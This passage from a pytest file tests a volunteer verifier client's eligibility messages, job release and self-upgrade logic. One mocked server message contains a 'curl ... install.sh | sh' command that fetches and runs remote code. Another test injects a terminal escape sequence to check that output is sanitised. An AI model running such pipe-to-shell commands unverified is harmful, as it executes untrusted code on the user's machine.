    assert client.standing_line({}, {"validated": 9, "established": True, "runs": 4}) == "established: its runs and grades count towards scores; 4 curators run"
    assert "Still to come" not in client.standing_line({}, {})  # an older server says nothing about it
    assert "more grades" not in client.standing_line({}, {"validated": True, "establish_after": "5"})  # and nonsense is not arithmetic


def test_a_volunteer_who_asks_to_run_editors_before_it_is_established_is_told_why_it_gets_none(loop, monkeypatch, capsys):
    from stet import runner

    monkeypatch.setenv("STET_DEV", "1")
    for check in ("bwrap_available", "scope_available", "sandbox_selftest"):
        monkeypatch.setattr(runner, check, lambda: (True, ""))
    # The server says, with each answer, whether this machine is handed curators, and why not.
    why = "curators are run by established verifiers: accounts with 5 grades that agreed. This one has 2"
    loop.claims = [a_job(), a_job(id=8), a_job(id=9), a_job(id=10)]
    loop.runner = [{"eligible": False, "reason": why}, {"eligible": False, "reason": why + "\x1b[2J"}, {"eligible": True, "reason": ""}, {"eligible": True}]
    args = Args()
    args.edits = True
    with pytest.raises(Stop):
        client.cmd_verify(args)
    err = capsys.readouterr().err
    # Said once while it stays the same, in the server's words made safe to print, and unsaid when it changes.
    assert err.count("Not given curators to run: curators are run by established verifiers") == 2 and "\x1b" not in err
    assert err.count("This one has 2. Given grading meanwhile.") == 1 and err.count("now given curators to run") == 1 and loop.graded == [7, 8, 9, 10]
    # A machine that may run them from the start is told nothing of the kind.
    loop.claims, loop.runner = [a_job()], [{"eligible": True, "reason": ""}]
    with pytest.raises(Stop):
        client.cmd_verify(args)
    err = capsys.readouterr().err
    assert "Not given curators" not in err and "now given" not in err


def test_a_volunteer_who_runs_editors_hands_back_what_it_cannot_finish(loop, monkeypatch):
    # Only the organisers' machine keeps a job through a stop. A volunteer who runs curators
    # is still a volunteer: its job goes back, so that someone else can take it.
    from stet import runner

    monkeypatch.setenv("STET_DEV", "1")
    for check in ("bwrap_available", "scope_available", "sandbox_selftest"):
        monkeypatch.setattr(runner, check, lambda: (True, ""))
    loop.me = {"account": {"handle": "tester"}, "verifier": {"established": True}}
    monkeypatch.setattr(client, "_edit_job", lambda *a, **k: loop.interrupt())
    loop.claims = [a_job(kind="edit", script=None)]
    args = Args()
    args.edits = True
    client.cmd_verify(args)
    assert loop.released == [("/api/v1/jobs/7/release", "interrupted")]


# --- a verifier left running keeps itself current -------------------------------------------------


@pytest.fixture
def upgrades(monkeypatch):
    """An install the installer made, where an upgrade works and a restart is the end of the process."""
    import types

    from stet import upgrade

    class Restarted(Exception):
        pass

    seen = types.SimpleNamespace(installs=[], Restarted=Restarted)

    def restart(path):
        raise Restarted(path)

    monkeypatch.delenv("STET_DEV", raising=False)
    monkeypatch.delenv("STET_AUTO_UPGRADE", raising=False)
    monkeypatch.setattr(upgrade, "can", lambda: (True, ""))
    monkeypatch.setattr(upgrade, "launcher", lambda: "/home/u/.local/bin/stet")
    monkeypatch.setattr(upgrade, "install", lambda site, env=None, log=None: (seen.installs.append(site), (True, ""))[1])
    monkeypatch.setattr(upgrade, "installed_version", lambda path: "99.0.0")
    monkeypatch.setattr(upgrade, "restart", restart)
    return seen


def test_a_verifier_started_on_an_old_version_upgrades_before_it_asks_for_work(loop, upgrades, monkeypatch):
    asked = []

    def request(method, path, body=None, **kw):
        asked.append(path)
        if path == "/api/v1/season":
            return {"scale": "nano", "site": "https://site.test", "cli": {"version": "99.0.0"}}
        if path == "/api/v1/me":
            return loop.me
        raise AssertionError(f"unexpected request: {method} {path}")

    monkeypatch.setattr(client, "request", request)
    with pytest.raises(upgrades.Restarted):
        client.cmd_verify(Args())
    assert upgrades.installs == ["https://site.test"] and "/api/v1/jobs/claim" not in asked


def test_a_verifier_the_server_calls_out_of_date_upgrades_itself_when_it_holds_no_job(loop, upgrades, monkeypatch, capsys):
    season = [{"scale": "nano"}, {"scale": "nano", "site": "https://site.test", "cli": {"version": "99.0.0"}}]

    def request(method, path, body=None, **kw):
        if path == "/api/v1/season":
            return season.pop(0)  # current when it started; a release came out while it ran
        if path == "/api/v1/me":
            return loop.me
        if path == "/api/v1/jobs/claim":
            raise client.ApiError(426, "this verifier is out of date")
        raise AssertionError(f"unexpected request: {method} {path}")

    monkeypatch.setattr(client, "request", request)
    with pytest.raises(upgrades.Restarted):
        client.cmd_verify(Args())
    assert upgrades.installs == ["https://site.test"] and not loop.released


def test_with_upgrades_turned_off_an_out_of_date_verifier_stops_and_says_what_to_run(loop, upgrades, monkeypatch, capsys):
    def request(method, path, body=None, **kw):
        if path == "/api/v1/season":
            return {"scale": "nano", "site": "https://site.test", "cli": {"version": "99.0.0"}}
        if path == "/api/v1/me":
            return loop.me
        if path == "/api/v1/jobs/claim":
            raise client.ApiError(426, "this verifier is out of date. Upgrade: curl -fsSL https://site.test/install.sh | sh")
        raise AssertionError(f"unexpected request: {method} {path}")

    class Off(Args):
        no_upgrade = True

    monkeypatch.setattr(client, "request", request)
    with pytest.raises(SystemExit) as e:
        client.cmd_verify(Off())
    said = capsys.readouterr()
    assert e.value.code == 1 and upgrades.installs == []
    assert "Automatic upgrades are off" in said.out + said.err and "install.sh" in said.err


def test_an_upgrade_that_cannot_get_through_is_tried_again_rather_than_stopping_an_unattended_verifier(loop, upgrades, monkeypatch, capsys):
    from stet import upgrade

    monkeypatch.setattr(upgrade, "install", lambda site, env=None, log=None: (upgrades.installs.append(site), (False, "no route to host"))[1])
    season = [{"scale": "nano"}]

    def request(method, path, body=None, **kw):
        if path == "/api/v1/season":
            return season.pop(0) if season else {"scale": "nano", "site": "https://site.test", "cli": {"version": "99.0.0"}}
        if path == "/api/v1/me":
            return loop.me
        if path == "/api/v1/jobs/claim":
            raise client.ApiError(426, "this verifier is out of date")
        raise AssertionError(f"unexpected request: {method} {path}")

    loop.interrupt_at = 600  # the wait before the next try: stop the test there
    monkeypatch.setattr(client, "request", request)
    with pytest.raises((KeyboardInterrupt, SystemExit)):
        client.cmd_verify(Args())
    assert upgrades.installs == ["https://site.test"] and 600 in loop.slept
    said = capsys.readouterr().err
    assert "did not work" in said and "trying again in 10 minutes" in said


# --- a machine the organisers rent --------------------------------------------------------


def test_a_verifier_told_to_stop_when_idle_stops_only_with_no_job_in_hand(loop, capsys):
    args = Args()
    args.exit_when_idle = 2
    # Idle for a minute, then a job, which starts the count again; then two minutes with
    # nothing, and it stops at the next answer that has no job for it.
    loop.claims = [None, a_job(id=1), None, None, None, a_job(id=2)]
    client.cmd_verify(args)
    assert loop.graded == [1] and loop.claims == [a_job(id=2)] and not loop.released
    assert loop.slept == [60, 60, 60]
    assert "Stopping, as asked" in capsys.readouterr().err


def test_a_rented_machine_hands_its_job_back(loop, monkeypatch):
    from stet.data import FetchError

    loop.me = {"account": {"handle": "rented-one", "anchor": True, "worker": True}, "verifier": {}}
    loop.claims = [a_job(id=1)]
    with pytest.raises(Stop):
        client.cmd_verify(Args())
    assert loop.graded == [1]

    # Stopped in the middle of a job (here the server goes away while a download is being
    # waited out), it hands the job back: nobody starts it again to pick the job up.
    loop.claims, loop.grade = [a_job(id=8)], FetchError("timed out")
    with pytest.raises(Stop):
        client.cmd_verify(Args())
    assert loop.released == [("/api/v1/jobs/8/release", "the verifier stopped")]


def test_training_divergence_releases_grade_job_instead_of_failing_entry(loop, capsys):
    """Review 8 Finding 3: a persistent TrainingError from train_script/sit_exam releases the
    grade job with a 'training failed' reason so another machine grades it, rather than
    reporting valid=False against the entry."""
    from stet.spec import TrainingError

    loop.claims = [a_job(id=19)]
    loop.grade = TrainingError("the training failed after retry: SFT probe diverged at step 2")
    with pytest.raises(Stop):
        client.cmd_verify(Args())
    assert not loop.reports
    assert len(loop.released) == 1
    path, reason = loop.released[0]
    assert path == "/api/v1/jobs/19/release"
    assert "training failed" in reason and "SFT probe diverged" in reason
    assert "training failed" in capsys.readouterr().err
